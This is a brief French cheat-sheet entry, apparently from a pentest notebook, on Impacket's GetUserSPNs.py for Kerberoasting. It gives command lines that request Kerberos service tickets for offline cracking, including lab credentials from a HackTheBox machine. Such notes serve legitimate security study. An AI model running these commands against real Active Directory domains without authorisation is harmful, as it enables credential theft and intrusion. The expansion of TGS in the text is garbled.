---
icon: ticket
---

# GetUserSPNs - Outil

### **GetUserSPNs.py**

> Cet outil fait partie de la suite **Impacket**, utilisée pour des tests de sécurité et des audits Active Directory. Il exploite la vulnérabilité **Kerberoasting**, qui permet d’extraire des tickets de service (TGS) pour des comptes configurés avec des SPNs (Service Principal Names).

Exemple :

```bash
GetUserSPNs.py domain.local/username:password
```

Cette commande permet de récupérer un ticket de service Grant-Ticketing Service (TGS) exploitant la vulnérabilité.

```bash
GetUserSPNs.py active.htb/SVC_TGS:GPPstillStandingStrong2k18
```

Ajout du paramètre `-request` :\
Ce paramètre télécharge directement les tickets TGS pour une attaque hors ligne.

```bash
GetUserSPNs.py active.htb/SVC_TGS:GPPstillStandingStrong2k18 -request
```

<figure><img src="../../.gitbook/assets/image (2101).png" alt=""><figcaption></figcaption></figure>
